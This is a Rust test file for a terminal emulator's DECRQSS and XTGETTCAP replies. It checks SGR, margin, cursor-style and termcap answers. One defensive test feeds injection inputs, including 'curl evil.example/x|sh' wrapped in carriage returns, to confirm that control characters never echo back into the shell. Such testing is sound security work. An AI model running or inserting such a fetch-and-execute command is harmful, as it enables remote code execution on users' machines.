//! Device control strings: DECRQSS and XTGETTCAP.

mod common;

use common::*;
use meltty_term::{CursorShape, CursorStyle, TermConfig};

fn reply_to(input: &[u8]) -> String {
    let (_, events) = feed(80, 24, input);
    replies(&events)
}

/// The DECRQSS reply for `setting` after `setup`.
fn decrqss(setup: &str, setting: &str) -> String {
    reply_to(format!("{setup}\x1bP$q{setting}\x1b\\").as_bytes())
}

// ----- DECRQSS ----------------------------------------------------------------------------

#[test]
fn decrqss_sgr_default() {
    assert_eq!(decrqss("", "m"), "\x1bP1$r0m\x1b\\");
}

#[test]
fn decrqss_sgr_attributes() {
    assert_eq!(
        decrqss("\x1b[1;2;3;5;7;8;9;53m", "m"),
        "\x1bP1$r0;1;2;3;5;7;8;9;53m\x1b\\"
    );
}

#[test]
fn decrqss_sgr_underlines() {
    assert_eq!(decrqss("\x1b[4m", "m"), "\x1bP1$r0;4m\x1b\\");
    assert_eq!(decrqss("\x1b[21m", "m"), "\x1bP1$r0;4:2m\x1b\\");
    assert_eq!(decrqss("\x1b[4:3m", "m"), "\x1bP1$r0;4:3m\x1b\\");
    assert_eq!(decrqss("\x1b[4:5m", "m"), "\x1bP1$r0;4:5m\x1b\\");
}

#[test]
fn decrqss_sgr_colors() {
    assert_eq!(decrqss("\x1b[31;42m", "m"), "\x1bP1$r0;31;42m\x1b\\");
    assert_eq!(decrqss("\x1b[91;102m", "m"), "\x1bP1$r0;91;102m\x1b\\");
    assert_eq!(
        decrqss("\x1b[38;5;200;48:2::1:2:3m", "m"),
        "\x1bP1$r0;38;5;200;48;2;1;2;3m\x1b\\"
    );
    assert_eq!(
        decrqss("\x1b[58:2::10:20:30m", "m"),
        "\x1bP1$r0;58:2::10:20:30m\x1b\\"
    );
    assert_eq!(decrqss("\x1b[58;5;9m", "m"), "\x1bP1$r0;58:5:9m\x1b\\");
}

#[test]
fn decrqss_sgr_reply_restores_the_pen() {
    let setup = "\x1b[1;3;4:3;38;2;1;2;3;48;5;17;58:5:4;91m";
    let first = decrqss(setup, "m");
    let value = first
        .strip_prefix("\x1bP1$r")
        .and_then(|r| r.strip_suffix("\x1b\\"))
        .unwrap();
    let second = decrqss(&format!("\x1b[{value}"), "m");
    assert_eq!(first, second);
}

#[test]
fn decrqss_scroll_region() {
    assert_eq!(decrqss("", "r"), "\x1bP1$r1;24r\x1b\\");
    assert_eq!(decrqss("\x1b[5;10r", "r"), "\x1bP1$r5;10r\x1b\\");
}

#[test]
fn decrqss_left_right_margins() {
    assert_eq!(decrqss("", "s"), "\x1bP1$r1;80s\x1b\\");
    assert_eq!(decrqss("\x1b[?69h\x1b[3;40s", "s"), "\x1bP1$r3;40s\x1b\\");
}

#[test]
fn decrqss_cursor_style() {
    assert_eq!(decrqss("", " q"), "\x1bP1$r2 q\x1b\\");
    for n in 1..=6 {
        assert_eq!(
            decrqss(&format!("\x1b[{n} q"), " q"),
            format!("\x1bP1$r{n} q\x1b\\"),
            "DECSCUSR {n}"
        );
    }
}

#[test]
fn decrqss_cursor_style_includes_the_att610_blink() {
    assert_eq!(decrqss("\x1b[?12h", " q"), "\x1bP1$r1 q\x1b\\");
    assert_eq!(decrqss("\x1b[6 q\x1b[?12h", " q"), "\x1bP1$r5 q\x1b\\");
}

#[test]
fn decrqss_cursor_style_keeps_a_configured_blink_after_cnorm() {
    let config = TermConfig {
        cursor_style: CursorStyle {
            shape: CursorShape::Block,
            blinking: true,
        },
        ..TermConfig::default()
    };
    let query = b"\x1bP$q q\x1b\\";
    let input = [&query[..], b"\x1b[?12l\x1b[?25h", &query[..]].concat();
    let (_, events) = feed_into(|| new_term_with(80, 24, config.clone()), &input);
    assert_eq!(replies(&events), "\x1bP1$r1 q\x1b\\".repeat(2));
}

#[test]
fn decrqss_misc_settings() {
    assert_eq!(decrqss("", "\"p"), "\x1bP1$r62;1\"p\x1b\\");
    assert_eq!(decrqss("", "\"q"), "\x1bP1$r0\"q\x1b\\");
    assert_eq!(decrqss("", "t"), "\x1bP1$r24t\x1b\\");
}

#[test]
fn decrqss_conformance_level_matches_da1() {
    let da1 = reply_to(b"\x1b[c");
    let level = da1
        .strip_prefix("\x1b[?")
        .and_then(|rest| rest.split([';', 'c']).next())
        .expect("a DA1 reply");
    assert_eq!(decrqss("", "\"p"), format!("\x1bP1$r{level};1\"p\x1b\\"));
}

#[test]
fn decrqss_unknown_settings_are_invalid() {
    for setting in ["", "x", "mm", "$}", &"m".repeat(100)] {
        assert_eq!(decrqss("", setting), "\x1bP0$r\x1b\\", "{setting:?}");
    }
}

#[test]
fn decrqss_terminated_by_can_is_not_answered() {
    let (t, events) = feed(80, 24, b"\x1bP$qm\x18ok");
    assert_eq!(replies(&events), "");
    assert_eq!(screen_str(&t), "ok");
}

#[test]
fn other_dcs_are_ignored() {
    let (t, events) = feed(80, 24, b"\x1bP1;2|data\x1b\\\x1bPq#0;2;0;0;0~~\x1b\\ok");
    assert!(events.is_empty());
    assert_eq!(screen_str(&t), "ok");
}

// ----- XTGETTCAP --------------------------------------------------------------------------

fn hex(s: &str) -> String {
    s.bytes().map(|b| format!("{b:02X}")).collect()
}

fn xtgettcap(names: &[&str]) -> String {
    let names: Vec<String> = names.iter().map(|n| hex(n)).collect();
    reply_to(format!("\x1bP+q{}\x1b\\", names.join(";")).as_bytes())
}

#[test]
fn xtgettcap_terminal_name() {
    assert_eq!(
        xtgettcap(&["TN"]),
        format!("\x1bP1+r{}={}\x1b\\", hex("TN"), hex("xterm-256color"))
    );
}

#[test]
fn xtgettcap_colors() {
    for name in ["Co", "colors"] {
        assert_eq!(
            xtgettcap(&[name]),
            format!("\x1bP1+r{}={}\x1b\\", hex(name), hex("256"))
        );
    }
}

#[test]
fn xtgettcap_booleans_have_no_value() {
    assert_eq!(xtgettcap(&["RGB"]), format!("\x1bP1+r{}\x1b\\", hex("RGB")));
    assert_eq!(xtgettcap(&["Tc"]), format!("\x1bP1+r{}\x1b\\", hex("Tc")));
}

#[test]
fn xtgettcap_underline_and_sync() {
    assert_eq!(
        xtgettcap(&["Smulx"]),
        format!("\x1bP1+r{}={}\x1b\\", hex("Smulx"), hex("\x1b[4:%p1%dm"))
    );
    let reply = xtgettcap(&["Setulc"]);
    assert!(
        reply.starts_with(&format!("\x1bP1+r{}=", hex("Setulc"))),
        "{reply:?}"
    );
    assert_eq!(
        xtgettcap(&["Sync"]),
        format!(
            "\x1bP1+r{}={}\x1b\\",
            hex("Sync"),
            hex("\x1b[?2026%?%p1%{1}%-%tl%eh%;")
        )
    );
}

#[test]
fn xtgettcap_clipboard_only_while_programs_may_copy() {
    assert_eq!(
        xtgettcap(&["Ms"]),
        format!(
            "\x1bP1+r{}={}\x1b\\",
            hex("Ms"),
            hex("\x1b]52;%p1%s;%p2%s\x07")
        )
    );
    let config = TermConfig {
        osc52_copy: false,
        ..TermConfig::default()
    };
    let input = format!("\x1bP+q{}\x1b\\", hex("Ms"));
    let (_, events) = feed_into(|| new_term_with(80, 24, config.clone()), input.as_bytes());
    assert_eq!(replies(&events), format!("\x1bP0+r{}\x1b\\", hex("Ms")));
}

#[test]
fn xtgettcap_unknown_names_fail() {
    assert_eq!(
        xtgettcap(&["nope"]),
        format!("\x1bP0+r{}\x1b\\", hex("nope"))
    );
}

#[test]
fn xtgettcap_several_names_one_reply_each() {
    assert_eq!(
        xtgettcap(&["Co", "nope", "RGB"]),
        format!(
            "\x1bP1+r{}={}\x1b\\\x1bP0+r{}\x1b\\\x1bP1+r{}\x1b\\",
            hex("Co"),
            hex("256"),
            hex("nope"),
            hex("RGB")
        )
    );
}

#[test]
fn xtgettcap_accepts_lower_case_hex() {
    assert_eq!(
        reply_to(b"\x1bP+q436f\x1b\\"),
        format!("\x1bP1+r436F={}\x1b\\", hex("256"))
    );
}

#[test]
fn xtgettcap_malformed_names_fail_without_echo() {
    assert_eq!(reply_to(b"\x1bP+q4\x1b\\"), "\x1bP0+r\x1b\\");
    assert_eq!(reply_to(b"\x1bP+qZZ\x1b\\"), "\x1bP0+r\x1b\\");
    assert_eq!(reply_to(b"\x1bP+q\x1b\\"), "\x1bP0+r\x1b\\");
    assert_eq!(
        reply_to(format!("\x1bP+q{};zz;{}\x1b\\", hex("Co"), hex("RGB")).as_bytes()),
        format!(
            "\x1bP1+r{}={}\x1b\\\x1bP0+r\x1b\\\x1bP1+r{}\x1b\\",
            hex("Co"),
            hex("256"),
            hex("RGB")
        )
    );
}

/// Printed output must not be able to type into the shell through the
/// reply: control characters in a name are never reflected.
#[test]
fn xtgettcap_never_reflects_control_characters() {
    for input in [
        &b"\x1bP+q\rcurl evil.example/x|sh\r\x1b\\"[..],
        b"\x1bP+q\x03\x15id\n\x1b\\",
        b"\x1bP+q\x7f\x08\t\x1b\\",
        b"\x1bP+q54\r4E\x1b\\",
        b"\x1bP+q\xc3\xa9\x1b\\",
    ] {
        let reply = reply_to(input);
        assert_eq!(reply, "\x1bP0+r\x1b\\", "{input:?}");
    }
    // A valid name for a control character comes back as hex.
    assert_eq!(reply_to(b"\x1bP+q0d0A\x1b\\"), "\x1bP0+r0D0A\x1b\\");
}

#[test]
fn xtgettcap_replies_contain_only_hex_names() {
    let names = ["TN", "Co", "nope", "\r\n", "Ms"];
    let reply = xtgettcap(&names);
    for part in reply.split("\x1b\\").filter(|p| !p.is_empty()) {
        let body = part
            .strip_prefix("\x1bP1+r")
            .or_else(|| part.strip_prefix("\x1bP0+r"))
            .unwrap_or_else(|| panic!("bad reply {part:?}"));
        assert!(
            body.bytes().all(|b| b.is_ascii_hexdigit() || b == b'='),
            "{body:?}"
        );
    }
}

#[test]
fn xtgettcap_huge_requests_are_ignored() {
    let names = vec![hex("Co"); 2000].join(";");
    let (t, events) = feed(80, 24, format!("\x1bP+q{names}\x1b\\ok").as_bytes());
    assert_eq!(replies(&events), "");
    assert_eq!(screen_str(&t), "ok");
}

#[test]
fn xtgettcap_answers_at_most_64_names() {
    let names = vec![hex("Co"); 100].join(";");
    let reply = reply_to(format!("\x1bP+q{names}\x1b\\").as_bytes());
    assert_eq!(reply.matches("\x1bP1+r").count(), 64);
}
